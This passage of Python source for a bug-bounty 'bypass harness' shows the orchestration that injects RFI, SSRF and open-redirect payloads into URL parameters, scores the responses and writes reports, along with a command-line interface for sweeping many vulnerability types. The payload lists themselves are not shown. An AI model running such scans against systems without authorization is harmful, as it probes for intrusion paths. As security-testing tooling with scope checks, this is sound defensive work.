        results = await asyncio.gather(*coros, return_exceptions=True)

        for (category, payload, url), resp in zip(tasks, results):
            if isinstance(resp, (Exception, asyncio.CancelledError)):
                self.execution_errors += 1
            if isinstance(resp, (Exception, asyncio.CancelledError)) or resp is None:
                yield BypassResult(
                    success=False, vuln_type="rfi", technique="param_injection",
                    category=category, payload=payload, url=url,
                    status_code=0, evidence="", note="error: CancelledError" if isinstance(resp, asyncio.CancelledError) else "request_error",
                )
                continue
            if resp.extensions.get('bbh_waf_retry', False):
                yield _unknown_retry_result('rfi', category, payload, url, resp)
                continue
            matched = next((p for p in _RFI_CONFIRM_PATTERNS if p.lower() in resp.text.lower()), None)
            yield BypassResult(
                success=matched is not None, vuln_type="rfi", technique="param_injection",
                category=category, payload=payload, url=url,
                status_code=resp.status_code, evidence=resp.text[:200],
                note=f"matched={matched!r}" if matched else "",
            )

    # ── SSRF bypass ──────────────────────────────────────────────────────────

    async def _run_ssrf(
        self, target: str, param: str, client: httpx.AsyncClient, sem: asyncio.Semaphore
    ) -> AsyncIterator[BypassResult]:
        tasks = []
        for category, payloads in _SSRF_PAYLOADS.items():
            for payload in payloads:
                sep = "&" if "?" in target else "?"
                url = f"{target}{sep}{param}={payload}"
                tasks.append((category, payload, url))

        coros = [self._get_payload(client, url, semaphore=sem) for (_, _, url) in tasks]
        results = await asyncio.gather(*coros, return_exceptions=True)

        for (category, payload, url), resp in zip(tasks, results):
            if isinstance(resp, (Exception, asyncio.CancelledError)):
                self.execution_errors += 1
            if isinstance(resp, (Exception, asyncio.CancelledError)) or resp is None:
                yield BypassResult(
                    success=False, vuln_type="ssrf", technique="param_injection",
                    category=category, payload=payload, url=url,
                    status_code=0, evidence="", note="error: CancelledError" if isinstance(resp, asyncio.CancelledError) else "request_error",
                )
                continue
            if resp.extensions.get('bbh_waf_retry', False):
                yield _unknown_retry_result('ssrf', category, payload, url, resp)
                continue
            combined = resp.text + " ".join(f"{k}: {v}" for k, v in resp.headers.items())
            matched = next(
                (desc for pat, desc in _SSRF_CONFIRM_PATTERNS
                 if re.search(pat, combined, re.IGNORECASE)),
                None,
            )
            yield BypassResult(
                success=matched is not None, vuln_type="ssrf", technique="param_injection",
                category=category, payload=payload, url=url,
                status_code=resp.status_code, evidence=resp.text[:200],
                note=f"matched={matched!r}" if matched else "",
            )

    # ── Open redirect bypass ─────────────────────────────────────────────────

    async def _run_redirect(
        self, target: str, param: str, client: httpx.AsyncClient, sem: asyncio.Semaphore
    ) -> AsyncIterator[BypassResult]:
        tasks = []
        for category, payloads in _REDIRECT_PAYLOADS.items():
            for payload in payloads:
                sep = "&" if "?" in target else "?"
                url = f"{target}{sep}{param}={payload}"
                tasks.append((category, payload, url))

        coros = [self._get_payload(client, url, semaphore=sem) for (_, _, url) in tasks]
        results = await asyncio.gather(*coros, return_exceptions=True)

        for (category, payload, url), resp in zip(tasks, results):
            if isinstance(resp, (Exception, asyncio.CancelledError)):
                self.execution_errors += 1
            if isinstance(resp, (Exception, asyncio.CancelledError)) or resp is None:
                yield BypassResult(
                    success=False, vuln_type="redirect", technique="param_injection",
                    category=category, payload=payload, url=url,
                    status_code=0, evidence="", note="error: CancelledError" if isinstance(resp, asyncio.CancelledError) else "request_error",
                )
                continue
            if resp.extensions.get('bbh_waf_retry', False):
                yield _unknown_retry_result('redirect', category, payload, url, resp)
                continue
            location = resp.headers.get("location", "")
            header_hit = resp.status_code in (301, 302, 303, 307, 308) and _EVIL_DOMAIN in location
            body_hit   = bool(_META_REDIRECT_RE.search(resp.text))
            success    = header_hit or body_hit
            note       = "3xx_header" if header_hit else ("js_meta_body" if body_hit else "")
            yield BypassResult(
                success=success, vuln_type="redirect", technique="param_injection",
                category=category, payload=payload, url=url,
                status_code=resp.status_code, evidence=resp.text[:200], note=note,
            )


# ---------------------------------------------------------------------------
# Helpers
# ---------------------------------------------------------------------------

def _unknown_retry_result(vuln_type, category, payload, url, response):
    return BypassResult(success=False, vuln_type=vuln_type, technique='param_injection',
                        category=category, payload='[WAF retry variant unknown]', url=url,
                        status_code=response.status_code, evidence='', incomplete=True,
                        note='WAF retry response; effective variant unknown')


def _guess_param(url: str) -> Optional[str]:
    qs = parse_qs(urlparse(url).query)
    return next(iter(qs), None)


# ---------------------------------------------------------------------------
# Report writer
# ---------------------------------------------------------------------------

def _output_dir(program: Optional[str], custom_dir: Optional[str]) -> Path:
    if custom_dir:
        d = Path(custom_dir).expanduser()
    elif program:
        d = (
            Path.home()
            / "Shared"
            / "bounty_recon"
            / program
            / "agent_shared"
            / "findings"
            / "bypass"
        )
    else:
        d = Path.cwd() / "bypass_results"
    d.mkdir(parents=True, exist_ok=True)
    return d


def _write_report(path: Path, results: list[BypassResult], target: str, vuln_type: str) -> None:
    with open(path, "w") as f:
        f.write(f"# Bypass Harness Report\n")
        f.write(f"# Target:    {safe_text(target)}\n")
        f.write(f"# Type:      {vuln_type}\n")
        f.write(f"# Count:     {len(results)}\n")
        f.write("# These are result entries, not validated bypasses; independent validation is required.\n\n")
        for r in results:
            f.write(_display_result(r) + "\n")
            if r.evidence:
                f.write(f"  evidence: {r.evidence!r}\n")
            f.write("\n")


def _result_error_count(results: list[BypassResult]) -> int:
    return sum(1 for result in results if result.category == 'error' or
               result.note.startswith(('error:', 'request_error', 'module error:', 'detect error:')))


def _write_json(path: Path, results: list[BypassResult], target: str, vuln_type: str,
                deferred: Optional[dict[str, int]] = None,
                counts: Optional[dict[str, int]] = None, execution_errors: int = 0) -> None:
    request_counts = {key: (counts or {}).get(key, 0) for key in
                      ('generated', 'client_call_attempts', 'observed_responses',
                       'skipped_scope', 'deferred', 'unknown_failures',
                       'completed', 'errors')}
    # Wire dispatch is not observable at this boundary. Retain the legacy key
    # as null so existing readers cannot mistake client invocation for a send.
    request_counts['dispatched'] = None
    payload = {
        "target":    safe_text(target),
        "type":      vuln_type,
        "timestamp": datetime.utcnow().isoformat(),
        "schema_version": 2,
        "results":   [asdict(r) for r in results],
        "hits":      [asdict(r) for r in results if r.success],
        "incomplete_results": [asdict(r) for r in results if r.incomplete],
        "total":     len(results),
        "result_count": len(results),
        "result_error_count": _result_error_count(results),
        "request_counts": request_counts,
        "execution_errors": execution_errors,
        "hit_count": sum(1 for r in results if r.success),
        "deferred_requests_by_reason": dict(deferred or {}),
    }
    with open(path, "w") as f:
        json.dump(payload, f, indent=2)


def _display_result(result: BypassResult) -> str:
    """Label heuristic result entries without asserting a validated bypass."""
    if result.incomplete or result.status_code == 0:
        label = 'INCOMPLETE'
    elif result.vuln_type in ('cors', 'race') and result.success:
        label = 'WEAK OBSERVATION'
    elif result.success:
        label = 'CANDIDATE'
    else:
        label = 'MISS'
    line = result.to_line().split(' ', 1)[1]
    note = f"\n  note: {result.note}" if result.note else ''
    if result.vuln_type == 'race' and result.success and 'validate state changes' not in result.note.lower():
        note += '\n  validation: validate state changes and dynamic content; body variance is not proof'
    return f'[{label}] {line}{note}'


async def run_and_report(
    target: str,
    vuln_type: str,                  # 'sweep' or specific type
    param: Optional[str] = None,
    program: Optional[str] = None,
    output_dir: Optional[str] = None,
    timeout: int = 10,
    concurrency: int = 10,
    rps: float = DEFAULT_TARGET_RPS,
    verbose: bool = False,
    quiet: bool = False,
    stats: Optional[dict[str, int]] = None,
) -> tuple[list[BypassResult], list[BypassResult]]:
    """Run all techniques and write reports. Returns (successes, failures); `stats` is filled with the request counts."""
    _reject_url_userinfo(target)
    orchestrator = BypassOrchestrator(
        timeout=timeout, concurrency=concurrency,
        rps=rps, verbose=verbose, program=program,
    )

    successes: list[BypassResult] = []
    failures:  list[BypassResult] = []
    total = 0

    scanner = (
        orchestrator.run_sweep(target, param=param)
        if vuln_type == "sweep"
        else orchestrator.run_bypass(target, vuln_type, param=param)
    )

    async for result in scanner:
        total += 1
        if result.success:
            successes.append(result)
        else:
            failures.append(result)
        if result.success or result.incomplete or result.status_code == 0 or not quiet:
            print(_display_result(result), flush=True)

    out = _output_dir(program, output_dir)
    ts  = datetime.utcnow().strftime("%Y%m%d_%H%M%S")

    if vuln_type == "sweep":
        _write_json(out / f"full_sweep_{ts}.json",   successes + failures, target, vuln_type, orchestrator.deferred, orchestrator.request_counts, orchestrator.execution_errors)
        _write_report(out / f"full_sweep_{ts}.txt",  successes + failures, target, vuln_type)
    else:
        _write_json(out / f"{vuln_type}_{ts}.json",  successes + failures, target, vuln_type, orchestrator.deferred, orchestrator.request_counts, orchestrator.execution_errors)
        _write_report(out / f"{vuln_type}_{ts}.txt", successes + failures, target, vuln_type)

    # Always update summary.json
    _write_json(out / "summary.json", successes + failures, target, vuln_type, orchestrator.deferred, orchestrator.request_counts, orchestrator.execution_errors)

    if stats is not None:
        stats.update(orchestrator.request_counts, execution_errors=orchestrator.execution_errors)
    if orchestrator.deferred:
        print(f"[*] Deferred request attempts/mutations by reason: {dict(orchestrator.deferred)}", flush=True)

    counts = orchestrator.request_counts
    print(f"\n[*] Client-call attempts {counts['client_call_attempts']}; "
          f"observed HTTP responses {counts['observed_responses']}; "
          f"generated {counts['generated']}; skipped by scope {counts['skipped_scope']}; "
          f"deferred {counts['deferred']}; unknown request failures {counts['unknown_failures']}", flush=True)
    all_results = successes + failures
    weak = sum(r.success and not r.incomplete and r.status_code != 0 and r.vuln_type in ('cors', 'race') for r in all_results)
    candidates = sum(r.success and not r.incomplete and r.status_code != 0 and r.vuln_type not in ('cors', 'race') for r in all_results)
    incomplete = sum(r.incomplete or r.status_code == 0 for r in all_results)
    print(f"[*] Results: {total} entries; {candidates} candidates, {weak} weak observations, "
          f"{incomplete} incomplete, {total - candidates - weak - incomplete} other non-hits (includes errors/deferrals)", flush=True)
    print("[*] These are result entries, not validated bypasses; independent validation is required.", flush=True)
    print(f"[*] Error-labelled result entries: {_result_error_count(all_results)} (may include deferrals)", flush=True)
    print(f"[*] Unhandled task/detect/scan execution errors: {orchestrator.execution_errors}", flush=True)
    print(f"[*] Reports written to: {out}", flush=True)

    return successes, failures


# ---------------------------------------------------------------------------
# CLI
# ---------------------------------------------------------------------------

_ALL_TYPES = ["sweep", "cors", "xxe", "traversal", "ssti", "race", "idor",
              "403", "lfi", "rfi", "ssrf", "redirect", "auto"]


def _build_parser() -> argparse.ArgumentParser:
    p = argparse.ArgumentParser(
        description=(
            "Bypass Meta-Harness — orchestrates ALL bypass checks or runs a single type.\n"
            "Omit --type to run full sweep (cors, xxe, ssrf, traversal, ssti, race, idor)."
        ),
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  # Full sweep (all bypass types):
  %(prog)s --target "https://target.com/" --program myprogram

  # Single type:
  %(prog)s --target "https://target.com/admin"              --type 403
  %(prog)s --target "https://target.com/api/user/123"       --type idor
  %(prog)s --target "https://target.com/fetch?url=x"        --type ssrf      --param url
  %(prog)s --target "https://target.com/dl?file=x"          --type lfi       --param file
  %(prog)s --target "https://target.com/login?next=x"       --type redirect  --param next
  %(prog)s --target "https://target.com/tpl?page=x"         --type traversal --param page
  %(prog)s --target "https://target.com/search?q=x"         --type ssti
  %(prog)s --target "https://target.com/redeem"             --type race
  %(prog)s --target "https://target.com/api.xml"            --type xxe
  %(prog)s --target "https://target.com/api"                --type cors
        """,
    )
    p.add_argument("--target",  "-t", required=True, help="Target URL")
    p.add_argument(
        "--type", "-T", default="sweep",
        choices=_ALL_TYPES,
        help="Bypass type (default: sweep = run all)",
    )
    p.add_argument("--param",       "-p",              help="Parameter name to inject into")
    p.add_argument("--program",                        help="Program slug; require saved scope grants for targets (also selects output dir)")
    p.add_argument("--output-dir",  "-o",              help="Output directory override")
    p.add_argument("--timeout",     type=int, default=10,  help="Request timeout seconds (default: 10)")
    p.add_argument("--concurrency", "-c", type=int, default=10, help="Max parallel requests (default: 10)")
    p.add_argument("--rps",         type=float, default=DEFAULT_TARGET_RPS, help=f"Requests per second (default: {DEFAULT_TARGET_RPS})")
    p.add_argument("--verbose",     "-v", action="store_true", help="Verbose debug output")
    p.add_argument("--quiet",       "-q", action="store_true", help="Only show hits")
    return p


def main() -> None:
    parser = _build_parser()
    args = parser.parse_args()

    try:
        _reject_url_userinfo(args.target)
    except ValueError as exc:
        parser.error(str(exc))

    mode = "FULL SWEEP" if args.type == "sweep" else args.type.upper()
    print(f"[*] Bypass Meta-Harness", flush=True)
    print(f"[*] Target:  {safe_text(args.target)}", flush=True)
    print(f"[*] Mode:    {mode}", flush=True)
    if args.param:
        print(f"[*] Param:   {safe_text(args.param)}", flush=True)
    if args.program:
        print(f"[*] Program: {args.program}", flush=True)
    print(flush=True)

    stats: dict[str, int] = {}
    successes, failures = asyncio.run(run_and_report(
        target=args.target,
        vuln_type=args.type,
        param=args.param,
        program=args.program,
        output_dir=args.output_dir,
        timeout=args.timeout,
        concurrency=args.concurrency,
        rps=args.rps,
        verbose=args.verbose,
        quiet=args.quiet,
        stats=stats,
    ))
    if not stats.get("observed_responses"):
        sys.exit("NOT MEASURED: the target never answered, so this says nothing about it")
    # Tests we held back on purpose are listed as deferred above; these are the ones we sent and lost.
    lost = max(stats.get("unknown_failures", 0), stats.get("execution_errors", 0)) + sum(
        result.incomplete for result in [*successes, *failures])
    if lost:
        print(f"INCOMPLETE: {lost} tests got no usable answer", file=sys.stderr)
        sys.exit(3)


if __name__ == "__main__":
    main()
